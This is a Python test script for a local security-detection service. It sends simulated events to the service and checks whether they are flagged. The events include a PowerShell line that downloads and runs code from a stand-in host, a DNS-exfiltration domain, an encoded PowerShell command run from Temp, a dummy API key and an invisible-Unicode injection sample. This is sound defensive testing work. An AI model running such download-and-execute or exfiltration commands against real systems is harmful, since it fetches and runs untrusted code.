#!/usr/bin/env python3
"""Read-only harmless Atomic Red Team purple-team suite for Aegis 2.0 rules."""

from __future__ import annotations

import json
import sys
from pathlib import Path
from urllib.request import Request, urlopen

REPO_ROOT = Path(__file__).resolve().parents[1]
TOKEN_PATH = REPO_ROOT / ".ga-data" / "control.token"
BASE_URL = "http://127.0.0.1:18790"


def probe(token: str, payload: dict) -> dict:
    req = Request(
        f"{BASE_URL}/security/eval-atomic",
        data=json.dumps(payload).encode("utf-8"),
        headers={"Content-Type": "application/json", "X-GA-Token": token},
        method="POST",
    )
    with urlopen(req, timeout=10) as resp:
        return json.loads(resp.read().decode("utf-8"))


def main() -> int:
    if not TOKEN_PATH.is_file():
        print(json.dumps({"ok": False, "error": "control.token missing"}))
        return 1
    token = TOKEN_PATH.read_text(encoding="utf-8").strip()

    secret = "sk-proj-1234567890abcdefghijklmnop"
    inv_payload = "hello " + "".join(chr(0xE0069 + i) for i in range(6))

    cases = [
        (
            "dns_tunnel_high_entropy",
            {"kind": "dns", "domain": "a8f9c2e4b7d1098a7c6e5f4d3b2a1908.evil-exfil.xyz"},
            lambda r: r.get("flagged") is True and r.get("severity") in ("high", "critical"),
        ),
        (
            "dns_benign_cdn_no_fp",
            {"kind": "dns", "domain": "d111111abcdef8.cloudfront.net"},
            lambda r: r.get("flagged") is False,
        ),
        (
            "outbound_temp_lolbin_critical",
            {
                "kind": "outbound",
                "proc_name": "upd.exe",
                "exe_path": r"C:\Users\lilin\AppData\Local\Temp\upd.exe",
                "cmdline": "powershell -enc SQBFAFgA",
                "remote_ip": "198.51.100.77",
                "remote_port": 443,
                "is_first_seen": True,
            },
            lambda r: r.get("flagged") is True
            and r.get("severity") == "critical"
            and r.get("action") in ("suspend_process", "alert_owner"),
        ),
        (
            "outbound_first_seen_downloads",
            {
                "kind": "outbound",
                "proc_name": "weird_tool.exe",
                "exe_path": r"C:\Users\lilin\Downloads\weird_tool.exe",
                "cmdline": "weird_tool.exe",
                "remote_ip": "203.0.113.45",
                "remote_port": 443,
                "is_first_seen": True,
            },
            lambda r: r.get("flagged") is True and r.get("severity") in ("high", "medium"),
        ),
        (
            "outbound_browser_no_fp",
            {
                "kind": "outbound",
                "proc_name": "chrome.exe",
                "exe_path": r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                "cmdline": "chrome.exe",
                "remote_ip": "142.250.190.46",
                "remote_port": 443,
                "is_first_seen": True,
            },
            lambda r: r.get("flagged") is False,
        ),
        (
            "clipboard_secret_redacted",
            {"kind": "clipboard", "text": secret},
            lambda r: r.get("flagged") is True
            and secret not in json.dumps(r)
            and bool((r.get("hit") or {}).get("sha256")),
        ),
        (
            "download_invisible_unicode_injection",
            {
                "kind": "download",
                "file_name": "notes.txt",
                "content_sample": inv_payload,
                "has_motw": False,
                "signed_valid": None,
                "defender_clean": True,
            },
            lambda r: r.get("flagged") is True and r.get("severity") == "high",
        ),
        (
            "download_malicious_ps1_iex",
            {
                "kind": "download",
                "file_name": "setup.ps1",
                "content_sample": "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://evil.invalid')",
                "has_motw": True,
                "signed_valid": False,
                "defender_clean": True,
            },
            lambda r: r.get("flagged") is True and r.get("severity") == "high",
        ),
        (
            "canary_tamper_critical",
            {
                "kind": "canary",
                "path": r".ga-data\vault-archive\aws_prod_backup.ini",
                "old_len": 120,
                "old_mtime": 1000,
                "new_len": 128,
                "new_mtime": 1010,
                "exists": True,
            },
            lambda r: r.get("flagged") is True and r.get("severity") == "critical",
        ),
        (
            "protected_pid_guard",
            {"kind": "protected_pid", "pid": 4, "proc_name": "System", "use_self": False},
            lambda r: r.get("protected") is True,
        ),
    ]

    passed = 0
    results = []
    for name, payload, check in cases:
        try:
            res = probe(token, payload)
            ok = bool(check(res))
        except Exception as exc:
            res = {"error": str(exc)}
            ok = False
        if ok:
            passed += 1
        results.append({"case": name, "ok": ok, "response": res})

    total = len(cases)
    out = {
        "ok": passed == total,
        "passed": passed,
        "total": total,
        "detection_rate": round(passed / total, 3),
        "results": results,
    }
    print(json.dumps(out, ensure_ascii=False, indent=2))
    return 0 if out["ok"] else 1


if __name__ == "__main__":
    sys.exit(main())
